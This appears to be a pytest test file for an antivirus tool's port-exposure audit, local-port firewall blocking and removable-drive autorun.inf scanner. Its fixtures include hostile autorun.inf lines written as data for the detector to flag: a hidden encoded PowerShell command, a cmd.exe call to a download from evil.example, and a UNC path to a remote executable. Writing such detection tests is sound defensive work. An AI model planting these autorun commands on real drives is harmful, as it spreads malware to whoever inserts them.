"""0.69.0 新防护项目：监听端口暴露巡检 / 入站本机端口阻断 / 可移动盘 autorun.inf 巡检。"""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from dreamav.network import wfp, wfp_backend
from dreamav.scan import netmon, removable


def _conn(local: str, *, status: str = "LISTEN", kind: str = "TCP", pid: int = 0,
          process: str = "", exe: str = "", user_writable: bool = False) -> dict:
    return {
        "pid": pid, "process": process, "exe": exe, "local": local, "remote": "",
        "status": status, "type": kind, "family": "IPv4", "user_writable": user_writable,
    }


def test_loopback_detection_keeps_wildcard_listeners_visible() -> None:
    assert netmon._is_loopback("127.0.0.1:445") is True
    assert netmon._is_loopback("[::1]:445") is True
    assert netmon._is_loopback("0.0.0.0:445") is False
    assert netmon._is_loopback("[::]:445") is False
    assert netmon._is_loopback("192.168.1.10:445") is False
    assert netmon._is_wildcard("0.0.0.0:445") is True
    assert netmon._is_wildcard("[::]:445") is True
    assert netmon._is_wildcard("192.168.1.10:445") is False


def test_list_connections_includes_wildcard_and_udp_listener(monkeypatch: pytest.MonkeyPatch) -> None:
    raw = [
        SimpleNamespace(status="LISTEN", type="SOCK_STREAM", laddr=("0.0.0.0", 445),
                        raddr=(), pid=0, family=2),
        SimpleNamespace(status="NONE", type="SOCK_DGRAM", laddr=("0.0.0.0", 5353),
                        raddr=(), pid=0, family=2),
        SimpleNamespace(status="LISTEN", type="SOCK_STREAM", laddr=("127.0.0.1", 8080),
                        raddr=(), pid=0, family=2),
    ]
    monkeypatch.setattr(netmon.psutil, "net_connections", lambda kind="inet": raw)
    result = netmon.list_connections(limit=10, include_loopback=False, include_listening=True)
    assert result["ok"] is True
    locals_ = {row["local"] for row in result["connections"]}
    assert locals_ == {"0.0.0.0:445", "0.0.0.0:5353"}
    by_local = {row["local"]: row for row in result["connections"]}
    assert by_local["0.0.0.0:445"]["status"] == "LISTEN"
    assert by_local["0.0.0.0:445"]["type"] == "TCP"
    assert by_local["0.0.0.0:5353"]["status"] == "LISTEN"
    assert by_local["0.0.0.0:5353"]["type"] == "UDP"

    active_only = netmon.list_connections(limit=10, include_loopback=False, include_listening=False)
    assert active_only["ok"] is True and active_only["connections"] == []


def test_audit_listening_ports_classifies_exposure_and_risk() -> None:
    connections = [
        _conn("0.0.0.0:445", pid=4, process="System", exe=r"C:\Windows\System32\drivers\srv.sys"),
        _conn("[::]:445", pid=4, process="System", exe=r"C:\Windows\System32\drivers\srv.sys"),
        _conn("192.168.1.10:3389", pid=100, process="svchost.exe", exe=r"C:\Windows\System32\svchost.exe"),
        _conn("127.0.0.1:6379", pid=200, process="redis.exe", exe=r"C:\Program Files\Redis\redis.exe"),
        _conn("0.0.0.0:55555", pid=300, process="custom.exe", exe=r"C:\Users\u\AppData\Local\custom.exe",
              user_writable=True),
        _conn("0.0.0.0:53", kind="UDP", pid=400, process="dns.exe", exe=r"C:\dns.exe"),
    ]
    data = netmon.audit_listening_ports(connections=connections, limit=50)
    assert data["ok"] is True and data["total"] == 5
    by_hint = {row["rule_hint"]: row for row in data["items"]}

    smb = by_hint["TCP:445"]
    assert smb["severity"] == "critical" and smb["exposed"] is True
    assert smb["exposure"] == "all" and smb["blockable"] is True
    assert smb["score"] == 90 and smb["service"] == "SMB"
    assert len(smb["binds"]) == 2 and sorted(smb["binds"]) == ["0.0.0.0:445", "[::]:445"]
    assert smb["recommended_action"] == "block_inbound"

    rdp = by_hint["TCP:3389"]
    assert rdp["severity"] == "high" and rdp["exposure"] == "interface"
    assert rdp["exposed"] is True and rdp["score"] == 65

    local_redis = by_hint["TCP:6379"]
    assert local_redis["severity"] == "info" and local_redis["exposed"] is False
    assert local_redis["blockable"] is False and local_redis["score"] == 0

    unknown = by_hint["TCP:55555"]
    assert unknown["severity"] == "medium" and unknown["score"] == 50
    assert "用户可写目录" in unknown["risk_reason"]

    dns = by_hint["UDP:53"]
    assert dns["severity"] == "low" and dns["blockable"] is True and dns["score"] == 30

    assert data["exposed"] == 4 and data["high_risk"] == 2
    assert data["by_severity"]["critical"] == 1 and data["by_severity"]["info"] == 1
    # 排序：critical 在前，info 在最后。
    assert data["items"][0]["rule_hint"] == "TCP:445"
    assert data["items"][-1]["severity"] == "info"

    limited = netmon.audit_listening_ports(connections=connections, limit=2)
    assert len(limited["items"]) == 2 and limited["truncated"] is True


def test_wfp_validate_and_block_supports_local_port() -> None:
    checked = wfp.validate_rule("", "", "TCP", "Inbound", "", local_port=445)
    assert checked["ok"] is True
    assert checked["local_port"] == 445 and checked["port"] == 0
    assert checked["direction"] == "Inbound"
    assert wfp.validate_rule("1.1.1.1", 443, "TCP", "Outbound", "", local_port=70000)["ok"] is False
    assert wfp.validate_rule("", "", "TCP", "Inbound", "", local_port="abc")["ok"] is False
    assert wfp.validate_rule("", "", "TCP", "Inbound", "", local_port=0)["ok"] is False

    scripts: list[str] = []

    def fake_run(script: str, timeout: int = 20) -> SimpleNamespace:
        scripts.append(script)
        return SimpleNamespace(returncode=0, stdout="created", stderr="")

    old_run = wfp._run
    wfp._run = fake_run  # type: ignore[assignment]
    try:
        inbound = wfp.block(direction="Inbound", protocol="TCP", name="PortGuard-445", local_port=445)
        outbound = wfp.block("203.0.113.5", 443, "TCP", "Outbound", "", "RemoteGuard")
    finally:
        wfp._run = old_run
    assert inbound["ok"] is True and inbound["rule"]["LocalPort"] == 445
    assert "-LocalPort 445" in scripts[0] and "-RemotePort" not in scripts[0]
    assert outbound["ok"] is True and "-RemotePort 443" in scripts[1]
    assert "-LocalPort" not in scripts[1]


def test_wfp_backend_local_port_falls_back_to_firewall_when_driver_ready(
        monkeypatch: pytest.MonkeyPatch) -> None:
    calls: list[dict] = []

    def fake_firewall(remote_address="", remote_port="", protocol="TCP", direction="Outbound",
                      program="", name="", local_port=""):
        calls.append({
            "remote_address": remote_address, "remote_port": remote_port,
            "protocol": protocol, "direction": direction, "program": program,
            "name": name, "local_port": local_port,
        })
        return {"ok": True, "backend": "windows-firewall/wfp"}

    monkeypatch.setattr(wfp_backend.abi, "driver_status", lambda: {"ready": True})
    monkeypatch.setattr(wfp_backend.wfp, "block", fake_firewall)
    result = wfp_backend.block("", "", "TCP", "Inbound", "", "PortGuard-445", "driver",
                               local_port=445)
    assert result["ok"] is True
    assert "本机端口" in result["fallback_reason"]
    assert len(calls) == 1
    assert calls[0]["direction"] == "Inbound" and calls[0]["local_port"] == 445
    assert calls[0]["remote_port"] == 0


def test_web_api_network_and_removable_new_readonly_entries(
        monkeypatch: pytest.MonkeyPatch) -> None:
    from dreamav.gui_web.api import WebApi

    captured: dict = {}

    def fake_block(remote_address="", remote_port="", protocol="TCP", direction="Outbound",
                   program="", name="", backend="", local_port=""):
        captured.update({
            "remote_address": remote_address, "remote_port": remote_port,
            "protocol": protocol, "direction": direction, "program": program,
            "name": name, "backend": backend, "local_port": local_port,
        })
        return {"ok": True}

    monkeypatch.setattr(wfp_backend, "block", fake_block)
    api = WebApi()
    result = api.wfp_block("", "", "TCP", "Inbound", "", "PortGuard", "", "445")
    assert result["ok"] is True
    assert captured["direction"] == "Inbound" and captured["local_port"] == "445"
    assert captured["remote_port"] == ""

    # 监听端口巡检 API 可在当前环境直接只读调用（无监听端口时也返回稳定结构）。
    audit = api.network_listening_audit(limit=5)
    assert isinstance(audit, dict) and audit.get("ok") in (True, False)
    assert isinstance(audit.get("items", []), list)

    autorun_audit = api.removable_autorun_audit()
    assert autorun_audit["ok"] is True
    assert isinstance(autorun_audit["checked"], int)
    assert isinstance(autorun_audit["findings"], list)


def test_inspect_autorun_detects_executable_payload(tmp_path: Path) -> None:
    payload = b"MZ" + b"payload" * 20
    (tmp_path / "setup.exe").write_bytes(payload)
    (tmp_path / "autorun.inf").write_text(
        "[autorun]\nopen=setup.exe\nlabel=USB\nicon=setup.exe,0\n", encoding="utf-8")
    result = removable.inspect_autorun(tmp_path, hash_targets=True)
    assert result["ok"] is True and result["present"] is True
    assert result["severity"] == "high" and result["risk"] == "high"
    assert result["score"] == 80
    assert any("可执行" in reason for reason in result["reasons"])
    assert len(result["commands"]) == 1
    command = result["commands"][0]
    assert command["target"] == "setup.exe" and command["target_exists"] is True
    assert command["executable"] is True
    assert command["target_sha256"] == hashlib.sha256(payload).hexdigest()
    assert result["targets"][0]["size"] == len(payload)


def test_inspect_autorun_flags_suspicious_and_unc_commands(tmp_path: Path) -> None:
    (tmp_path / "autorun.inf").write_text(
        "[AutoRun]\nshellexecute=powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA\n"
        "shell\\open\\command=cmd.exe /c http://evil.example/a.exe\n", encoding="utf-8")
    result = removable.inspect_autorun(tmp_path)
    assert result["severity"] == "high" and result["score"] == 90
    assert len(result["commands"]) == 2
    assert all(any("脚本解释器" in risk or "下载器" in risk or "隐藏窗口" in risk
                   for risk in cmd["risks"]) for cmd in result["commands"])
    assert any("高危命令特征" in reason for reason in result["reasons"])

    unc_dir = tmp_path / "unc"
    unc_dir.mkdir()
    (unc_dir / "autorun.inf").write_text(
        "[autorun]\nopen=\\\\203.0.113.5\\share\\evil.exe\n", encoding="utf-8")
    unc = removable.inspect_autorun(unc_dir)
    assert unc["severity"] == "high" and unc["score"] == 90
    assert unc["commands"][0]["target_exists"] is False
    assert any("UNC" in risk for risk in unc["commands"][0]["risks"])


def test_inspect_autorun_benign_label_and_missing_and_oversize(tmp_path: Path) -> None:
    missing = removable.inspect_autorun(tmp_path)
    assert missing["ok"] is True and missing["present"] is False
    assert missing["severity"] == "none" and missing["score"] == 0

    benign_dir = tmp_path / "benign"
    benign_dir.mkdir()
    (benign_dir / "autorun.inf").write_text("[autorun]\nlabel=MyUSB\nicon=folder.ico\n",
                                            encoding="utf-8")
    benign = removable.inspect_autorun(benign_dir)
    assert benign["present"] is True and benign["commands"] == []
    assert benign["severity"] == "low" and benign["score"] == 10

    big_dir = tmp_path / "big"
    big_dir.mkdir()
    (big_dir / "autorun.inf").write_bytes(b"[autorun]\nlabel=big\n;" + b"x" * (removable.MAX_AUTORUN_BYTES + 10))
    big = removable.inspect_autorun(big_dir)
    assert big["present"] is True and big["truncated"] is True
    assert big["severity"] == "high"
    assert any("256 KB" in reason for reason in big["reasons"])


def test_inspect_autorun_decodes_utf16_and_audit_aggregates(tmp_path: Path) -> None:
    drive = tmp_path / "drive"
    drive.mkdir()
    (drive / "autorun.inf").write_bytes(
        "[autorun]\nopen=run.exe\n".encode("utf-16"))
    result = removable.inspect_autorun(drive)
    assert result["present"] is True and len(result["commands"]) == 1
    assert result["commands"][0]["target"] == "run.exe"

    empty = tmp_path / "empty"
    empty.mkdir()
    audit = removable.audit_removable_autoruns([drive, empty])
    assert audit["ok"] is True and audit["checked"] == 2
    assert audit["present_count"] == 1 and len(audit["findings"]) == 1
    assert audit["findings"][0]["drive"] == str(drive)
    assert audit["risky_count"] == 1
    assert audit["findings"][0]["severity"] == "high"
    policy = removable.autorun_policy_status()
    assert policy["ok"] is True
    if policy.get("supported"):
        assert "removable_autorun_disabled" in policy


def test_cli_port_and_autorun_audit_commands(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                              capsys: pytest.CaptureFixture[str]) -> None:
    from dreamav.cli import __main__ as cli

    monkeypatch.setattr(netmon, "audit_listening_ports", lambda limit=200: {
        "ok": True, "total": 1, "exposed": 1, "high_risk": 1, "note": "",
        "items": [{"severity": "critical", "rule_hint": "TCP:445", "process": "System",
                   "exposure_label": "全部网卡（含局域网）", "risk_reason": "SMB：Windows 文件共享/SMB"}],
    })
    assert cli.cmd_port_audit(SimpleNamespace(limit=10, json=False)) == 0
    out = capsys.readouterr().out
    assert "TCP:445" in out and "严重" in out and "高危 1 个" in out

    drive = tmp_path / "usb"
    drive.mkdir()
    (drive / "autorun.inf").write_text("[autorun]\nopen=evil.exe\n", encoding="utf-8")
    assert cli.cmd_autorun_audit(SimpleNamespace(paths=[str(drive)], hash_targets=False,
                                                 json=True)) == 0
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["ok"] is True and parsed["present_count"] == 1
    assert parsed["findings"][0]["drive"] == str(drive)
    assert parsed["findings"][0]["severity"] == "high"

    parser = cli.build_parser()
    port_args = parser.parse_args(["port-audit", "--json", "--limit", "5"])
    assert port_args.func is cli.cmd_port_audit and port_args.limit == 5
    auto_args = parser.parse_args(["autorun-audit", str(drive), "--hash-targets", "--json"])
    assert auto_args.func is cli.cmd_autorun_audit and auto_args.paths == [str(drive)]
    assert auto_args.hash_targets is True and auto_args.json is True
